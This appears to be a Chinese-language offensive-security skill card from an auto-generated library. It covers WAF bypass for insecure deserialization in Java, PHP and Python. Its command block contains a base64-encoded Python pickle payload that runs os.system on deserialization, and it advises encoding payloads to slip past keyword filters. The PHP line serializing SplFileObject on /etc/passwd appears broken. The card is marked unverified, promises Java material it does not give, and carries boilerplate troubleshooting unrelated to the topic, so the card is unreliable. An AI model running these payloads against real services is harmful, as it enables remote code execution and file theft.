---
title: "反序列化：Java/PHP/Python"
severity: high
product: ""
versions: ""
ports: ""
keywords: "反序列化,java,php,python,next-gen,appsec,deserialization-bypass,md,python｜web应用安全·绕过阶段｜反序列化,——,过滤,waf,绕过"
entry: "- 绕过后行为与直接利用一致，记录 WAF 拦截特征"
verified: false
sources: "HACKSEEK · next-gen/appsec/deserialization-bypass.md"
---

# 反序列化：Java/PHP/Python

> 域：Web应用安全 · 阶段：绕过 · 难度：高阶
> 定位：反序列化：Java/PHP/Python —— 过滤/WAF 绕过

## 目标与场景
不可信数据反序列化即代码执行： gadget 链是核心，先探测类型再选链。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
# PHP/Python 变体
php -r 'echo serialize(new SplFileObject("/etc/passwd"));' > p.txt
python - <<'EOF'
import pickle, base64, os
class P:
    def __reduce__(self): return (os.system, ('id',))
print(base64.b64encode(pickle.dumps(P())).decode())
EOF
# 关键字过滤：编码包装（base64/unicode escape）
```

## 验证方法
- 绕过后行为与直接利用一致，记录 WAF 拦截特征

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：deserialization
- 用 skill_search 检索：bypass
- 用 skill_search 检索：WAF
